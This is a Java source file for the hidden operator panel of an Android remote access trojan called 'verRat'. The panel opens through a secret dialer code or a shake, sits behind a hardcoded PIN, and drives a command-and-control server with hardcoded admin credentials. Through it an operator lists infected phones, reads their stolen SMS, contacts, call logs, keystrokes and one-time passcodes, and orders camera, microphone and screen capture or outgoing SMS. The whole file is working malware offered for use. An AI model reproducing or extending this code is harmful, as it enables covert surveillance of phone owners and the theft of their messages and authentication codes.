package com.verrat.client.panel;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.view.KeyEvent;
import android.webkit.*;
import android.widget.*;

import com.verrat.client.utils.SocketClient;

/**
 * Hidden in-app control panel.
 * Triggered by: dialer code (dial 99999) OR triple-shake.
 * PIN-protected. Full RTL Arabic dark UI over WebView.
 * Talks directly to C2 /api/* endpoints.
 */
public class PanelActivity extends Activity {

    private static final String PIN = "1234";
    private WebView wv;

    public static void launch(Context ctx) {
        Intent i = new Intent(ctx, PanelActivity.class);
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK
                 | Intent.FLAG_ACTIVITY_CLEAR_TOP);
        ctx.startActivity(i);
    }

    @Override
    protected void onCreate(Bundle state) {
        super.onCreate(state);
        askPin();
    }

    private void askPin() {
        EditText et = new EditText(this);
        et.setInputType(
            android.text.InputType.TYPE_CLASS_NUMBER |
            android.text.InputType.TYPE_NUMBER_VARIATION_PASSWORD);
        et.setHint("PIN");
        new AlertDialog.Builder(this)
            .setTitle("🔐 verRat")
            .setView(et)
            .setPositiveButton("OK", (d, w) -> {
                if (PIN.equals(et.getText().toString())) openPanel();
                else { Toast.makeText(this, "Wrong", Toast.LENGTH_SHORT).show(); finish(); }
            })
            .setNegativeButton("Cancel", (d, w) -> finish())
            .setCancelable(false)
            .show();
    }

    private void openPanel() {
        wv = new WebView(this);
        setContentView(wv);
        WebSettings ws = wv.getSettings();
        ws.setJavaScriptEnabled(true);
        ws.setDomStorageEnabled(true);
        ws.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        wv.addJavascriptInterface(new PanelBridge(this), "Android");
        wv.setWebChromeClient(new WebChromeClient());
        wv.loadData(html(), "text/html", "UTF-8");
    }

    @Override
    public boolean onKeyDown(int k, KeyEvent e) {
        if (k == KeyEvent.KEYCODE_BACK && wv != null && wv.canGoBack()) {
            wv.goBack(); return true;
        }
        return super.onKeyDown(k, e);
    }

    // ── Embedded HTML ───────────────────────────────────────────────────────
    private String html() {
        final String C2 = SocketClient.C2_BASE_URL;
        return "<!DOCTYPE html><html lang='ar' dir='rtl'>"
        + "<head><meta charset='UTF-8'>"
        + "<meta name='viewport' content='width=device-width,initial-scale=1'>"
        + "<style>"
        + "*{margin:0;padding:0;box-sizing:border-box;font-family:sans-serif}"
        + "body{background:#050505;color:#fff;min-height:100vh}"
        + ".hdr{background:#0a0a0a;border-bottom:1px solid #1a1a1a;padding:14px 16px;display:flex;justify-content:space-between;align-items:center}"
        + ".hdr h1{color:#ff0022;font-size:17px;font-weight:900}  .hdr small{color:#444;font-size:11px}"
        + ".tabs{display:flex;background:#080808;border-bottom:1px solid #111}"
        + ".tab{flex:1;padding:11px 4px;text-align:center;font-size:12px;color:#555;cursor:pointer;border-bottom:2px solid transparent}"
        + ".tab.on{color:#ff0022;border-bottom-color:#ff0022}"
        + ".pane{display:none;padding:14px 14px 80px} .pane.on{display:block}"
        + ".stats{display:flex;gap:10px;margin-bottom:14px}"
        + ".stat{flex:1;background:#111;border:1px solid #1e1e1e;border-radius:10px;padding:12px;text-align:center}"
        + ".stat .v{font-size:26px;font-weight:900;color:#ff0022} .stat .l{font-size:11px;color:#555;margin-top:2px}"
        + ".card{background:#111;border:1px solid #1e1e1e;border-radius:10px;padding:13px;margin-bottom:9px}"
        + ".card .nm{font-size:14px;font-weight:700} .card .mt{font-size:11px;color:#555;margin:3px 0 9px}"
        + ".bgs{display:flex;flex-wrap:wrap;gap:5px;margin-bottom:9px}"
        + ".bg{padding:3px 9px;border-radius:50px;font-size:11px;font-weight:700}"
        + ".on2{background:#00ff4420;color:#00ff44} .off{background:#ff002215;color:#ff4444} .rt{background:#ff880020;color:#ff8800}"
        + ".grid{display:grid;grid-template-columns:repeat(3,1fr);gap:6px}"
        + ".btn{background:#0d0d0d;border:1px solid #1e1e1e;border-radius:8px;padding:9px 4px;text-align:center;cursor:pointer;font-size:11px;color:#aaa}"
        + ".btn:active{border-color:#ff0022;color:#ff0022} .btn i{font-size:19px;display:block;margin-bottom:3px}"
        + ".big{width:100%;padding:12px;background:#ff0022;border:none;border-radius:8px;color:#fff;font-size:14px;font-weight:700;cursor:pointer;margin-top:6px}"
        + "select,input{width:100%;background:#111;border:1px solid #222;border-radius:8px;padding:10px 12px;color:#fff;font-size:14px;margin-bottom:9px;outline:none}"
        + ".log{background:#0a0a0a;border:1px solid #111;border-radius:8px;padding:11px;font-family:monospace;font-size:11px;color:#aaa;min-height:200px;max-height:400px;overflow-y:auto;white-space:pre-wrap}"
        + ".row{background:#111;border:1px solid #1a1a1a;border-radius:8px;padding:10px;margin-bottom:6px;font-size:13px}"
        + ".row .sub{font-size:11px;color:#ff0022;margin-bottom:3px}"
        + "</style></head><body>"

        // Header
        + "<div class='hdr'><h1>&#x1F480; verRat Panel</h1><small id='hs'>&#x1F534; ...</small></div>"

        // Tabs
        + "<div class='tabs'>"
        + "<div class='tab on'  onclick=\"T('bots')\">&#x1F4F1; &#x0623;&#x062C;&#x0647;&#x0632;&#x0629;</div>"
        + "<div class='tab'     onclick=\"T('data')\">&#x1F4CB; &#x0628;&#x064A;&#x0627;&#x0646;&#x0627;&#x062A;</div>"
        + "<div class='tab'     onclick=\"T('cmd')\">&#x1F4E4; &#x0623;&#x0648;&#x0627;&#x0645;&#x0631;</div>"
        + "<div class='tab'     onclick=\"T('log')\">&#x1F4DD; &#x0633;&#x062C;&#x0644;</div>"
        + "</div>"

        // Pane: Bots
        + "<div id='p-bots' class='pane on'>"
        + "<div class='stats'>"
        + "<div class='stat'><div class='v' id='sOn'>0</div><div class='l'>&#x0645;&#x062A;&#x0635;&#x0644;</div></div>"
        + "<div class='stat'><div class='v' id='sAll'>0</div><div class='l'>&#x0625;&#x062C;&#x0645;&#x0627;&#x0644;&#x064A;</div></div>"
        + "<div class='stat'><div class='v' id='sRt'>0</div><div class='l'>Root</div></div>"
        + "</div>"
        + "<div id='botList'>...</div>"
        + "</div>"

        // Pane: Data
        + "<div id='p-data' class='pane'>"
        + "<select id='dBot'><option value=''>-- &#x062C;&#x0647;&#x0627;&#x0632; --</option></select>"
        + "<select id='dType'>"
        + "<option value='sms'>SMS</option>"
        + "<option value='contacts'>&#x062C;&#x0647;&#x0627;&#x062A;</option>"
        + "<option value='calls'>&#x0645;&#x0643;&#x0627;&#x0644;&#x0645;&#x0627;&#x062A;</option>"
        + "<option value='keylogs'>Keylogger</option>"
        + "<option value='notifications'>OTP / &#x0625;&#x0634;&#x0639;&#x0627;&#x0631;&#x0627;&#x062A;</option>"
        + "</select>"
        + "<button class='big' onclick='fetchData()'>&#x062A;&#x062D;&#x0645;&#x064A;&#x0644;</button>"
        + "<div id='dataView' style='margin-top:12px'></div>"
        + "</div>"

        // Pane: Commands
        + "<div id='p-cmd' class='pane'>"
        + "<select id='cBot'><option value=''>-- &#x062C;&#x0647;&#x0627;&#x0632; --</option></select>"
        + "<select id='cType'>"
        + "<option value='get_sms'>&#x0633;&#x062D;&#x0628; SMS</option>"
        + "<option value='get_contacts'>&#x062C;&#x0647;&#x0627;&#x062A;</option>"
        + "<option value='get_calls'>&#x0645;&#x0643;&#x0627;&#x0644;&#x0645;&#x0627;&#x062A;</option>"
        + "<option value='get_location'>&#x0645;&#x0648;&#x0642;&#x0639;</option>"
        + "<option value='camera_start'>&#x0628;&#x062B; &#x0643;&#x0627;&#x0645;&#x064A;&#x0631;&#x0627;</option>"
        + "<option value='camera_stop'>&#x0625;&#x064A;&#x0642;&#x0627;&#x0641; &#x0643;&#x0627;&#x0645;&#x064A;&#x0631;&#x0627;</option>"
        + "<option value='mic_start'>&#x0645;&#x064A;&#x0643; &#x062A;&#x0633;&#x062C;&#x064A;&#x0644;</option>"
        + "<option value='screen_start'>&#x0628;&#x062B; &#x0634;&#x0627;&#x0634;&#x0629;</option>"
        + "<option value='send_sms'>&#x0625;&#x0631;&#x0633;&#x0627;&#x0644; SMS</option>"
        + "<option value='vibrate'>&#x0627;&#x0647;&#x062A;&#x0632;&#x0627;&#x0632;</option>"
        + "<option value='ping'>Ping</option>"
        + "</select>"
        + "<div id='smsF' style='display:none'>"
        + "<input id='smsN' placeholder='&#x0631;&#x0642;&#x0645;' type='tel'>"
        + "<input id='smsT' placeholder='&#x0646;&#x0635; &#x0627;&#x0644;&#x0631;&#x0633;&#x0627;&#x0644;&#x0629;'>"
        + "</div>"
        + "<button class='big' onclick='sendCmd()'>&#x0625;&#x0631;&#x0633;&#x0627;&#x0644;</button>"
        + "<div id='cRes' class='log' style='margin-top:11px;min-height:60px'></div>"
        + "</div>"

        // Pane: Log
        + "<div id='p-log' class='pane'><div id='logEl' class='log'></div></div>"

        // ── Script ──────────────────────────────────────────────────────────
        + "<script>"
        + "const C2='" + C2 + "';"
        + "let bots=[], lines=[];"
        + "function L(m){lines.unshift('['+new Date().toLocaleTimeString()+'] '+m);if(lines.length>200)lines.pop();document.getElementById('logEl').textContent=lines.join('\\n');}"
        + "function T(t){"
        + "  document.querySelectorAll('.pane').forEach(p=>p.classList.remove('on'));"
        + "  document.querySelectorAll('.tab').forEach(b=>b.classList.remove('on'));"
        + "  document.getElementById('p-'+t).classList.add('on');"
        + "  event.target.classList.add('on');"
        + "}"

        // login helper
        + "async function ensureAuth(){"
        + "  const r=await fetch(C2+'/api/bots',{credentials:'include'});"
        + "  if(r.status===401||r.status===302||r.status===403){"
        + "    await fetch(C2+'/login',{method:'POST',credentials:'include',"
        + "      headers:{'Content-Type':'application/x-www-form-urlencoded'},"
        + "      body:'username=admin&password=verrat2024'});"
        + "  }"
        + "}"

        // load bots
        + "async function loadBots(){"
        + "  try{"
        + "    await ensureAuth();"
        + "    const r=await fetch(C2+'/api/bots',{credentials:'include'});"
        + "    if(!r.ok){L('HTTP '+r.status);return;}"
        + "    bots=await r.json();"
        + "    renderBots();"
        + "  }catch(e){L('ERR: '+e.message);}"
        + "}"

        // render bots
        + "function renderBots(){"
        + "  const on=bots.filter(b=>b.is_online).length;"
        + "  document.getElementById('sOn').textContent=on;"
        + "  document.getElementById('sAll').textContent=bots.length;"
        + "  document.getElementById('sRt').textContent=bots.filter(b=>b.is_rooted).length;"
        + "  document.getElementById('hs').textContent=(on?'὾2':'🔴')+' '+on+' متصل';"
        // fill selects
        + "  ['dBot','cBot'].forEach(id=>{"
        + "    const s=document.getElementById(id);"
        + "    while(s.options.length>1)s.remove(1);"
        + "    bots.forEach(b=>{const o=new Option(b.manufacturer+' '+b.model+' ('+b.bot_id.slice(0,8)+')',b.bot_id);s.add(o);});"
        + "  });"
        // cards
        + "  document.getElementById('botList').innerHTML=!bots.length"
        + "    ?\"<p style='color:#555;text-align:center;padding:24px'>لا توجد أجهزة</p>\""
        + "    :bots.map(b=>`"
        + "<div class='card'>"
        + "<div class='nm'>${b.manufacturer||''} ${b.model||b.bot_id}</div>"
        + "<div class='mt'>${b.bot_id} &bull; ${b.last_seen||''}</div>"
        + "<div class='bgs'>"
        + "<span class='bg ${b.is_online?\"on2\":\"off\"}'>${b.is_online?'متصل':'غير متصل'}</span>"
        + "${b.is_rooted?\"<span class='bg rt'>ROOT</span>\":''}"
        + "<span class='bg' style='background:#111;color:#666'>&#x1F50B; ${b.battery||0}%</span>"
        + "</div>"
        + "<div class='grid'>"
        + "<div class='btn' onclick=\"qCmd('get_sms','${b.bot_id}')\"><i>&#x1F4AC;</i>SMS</div>"
        + "<div class='btn' onclick=\"qCmd('get_contacts','${b.bot_id}')\"><i>&#x1F464;</i>جهات</div>"
        + "<div class='btn' onclick=\"qCmd('get_calls','${b.bot_id}')\"><i>&#x1F4DE;</i>مكالم</div>"
        + "<div class='btn' onclick=\"qCmd('get_location','${b.bot_id}')\"><i>&#x1F4CD;</i>موقع</div>"
        + "<div class='btn' onclick=\"qCmd('camera_start','${b.bot_id}')\"><i>&#x1F4F7;</i>كاميرا</div>"
        + "<div class='btn' onclick=\"qCmd('vibrate','${b.bot_id}')\"><i>&#x1F4F3;</i>اهتزاز</div>"
        + "</div></div>"
        + "` ).join('');"
        + "}"

        // quick command from card
        + "async function qCmd(type,id){"
        + "  L('▶ '+type+' → '+id.slice(0,10));"
        + "  try{"
        + "    const r=await fetch(C2+'/api/bot/'+id+'/command',{method:'POST',credentials:'include',"
        + "      headers:{'Content-Type':'application/json'},body:JSON.stringify({type})});"
        + "    const j=await r.json();"
        + "    L('✔ '+JSON.stringify(j));"
        + "  }catch(e){L('✖ '+e.message);}"
        + "}"

        // fetch data
        + "async function fetchData(){"
        + "  const bot=document.getElementById('dBot').value;"
        + "  const dt=document.getElementById('dType').value;"
        + "  if(!bot){alert('اختر جهازاً');return;}"
        + "  L('὎5 '+dt+' من '+bot.slice(0,10));"
        + "  try{"
        + "    const r=await fetch(C2+'/api/bot/'+bot+'/data?dtype='+dt,{credentials:'include'});"
        + "    const rows=await r.json();"
        + "    const el=document.getElementById('dataView');"
        + "    if(!rows.length){el.innerHTML=\"<p style='color:#555;padding:16px'>لا توجد بيانات</p>\";return;}"
        + "    if(dt==='sms')el.innerHTML=rows.map(m=>`<div class='row'><div class='sub'>${m.address} &bull; ${m.type}</div>${m.body}</div>`).join('');"
        + "    else if(dt==='contacts')el.innerHTML=rows.map(c=>`<div class='row'><div class='sub'>${c.name}</div>${c.phone}</div>`).join('');"
        + "    else if(dt==='calls')el.innerHTML=rows.map(c=>`<div class='row'><div class='sub'>${c.number} &bull; ${c.type} &bull; ${c.duration}s</div>${c.name||''}</div>`).join('');"
        + "    else if(dt==='keylogs')el.innerHTML=rows.map(k=>`<div class='row'><div class='sub'>${k.app} &bull; ${k.time}</div>${k.text}</div>`).join('');"
        + "    else el.innerHTML=rows.map(n=>`<div class='row'><div class='sub'>${n.app}${n.is_otp?' 🔑 OTP: '+n.otp:''}</div><b>${n.title}</b><br>${n.body}</div>`).join('');"
        + "    L('✔ '+rows.length+' سجل');"
        + "  }catch(e){L('✖ '+e.message);}"
        + "}"

        // toggle SMS fields
        + "document.getElementById('cType').addEventListener('change',function(){"
        + "  document.getElementById('smsF').style.display=this.value==='send_sms'?'block':'none';"
        + "});"

        // send command
        + "async function sendCmd(){"
        + "  const bot=document.getElementById('cBot').value;"
        + "  const type=document.getElementById('cType').value;"
        + "  if(!bot){alert('اختر جهازاً');return;}"
        + "  let payload={type};"
        + "  if(type==='send_sms'){payload.number=document.getElementById('smsN').value;payload.text=document.getElementById('smsT').value;}"
        + "  L('▶ '+type+' → '+bot.slice(0,10));"
        + "  try{"
        + "    const r=await fetch(C2+'/api/bot/'+bot+'/command',{method:'POST',credentials:'include',"
        + "      headers:{'Content-Type':'application/json'},body:JSON.stringify(payload)});"
        + "    const j=await r.json();"
        + "    document.getElementById('cRes').textContent=JSON.stringify(j,null,2);"
        + "    L('✔ '+JSON.stringify(j));"
        + "  }catch(e){document.getElementById('cRes').textContent='ERR: '+e.message;L('✖ '+e.message);}"
        + "}"

        // init
        + "(async()=>{ await loadBots(); setInterval(loadBots,15000); })();"
        + "</script></body></html>";
    }
}
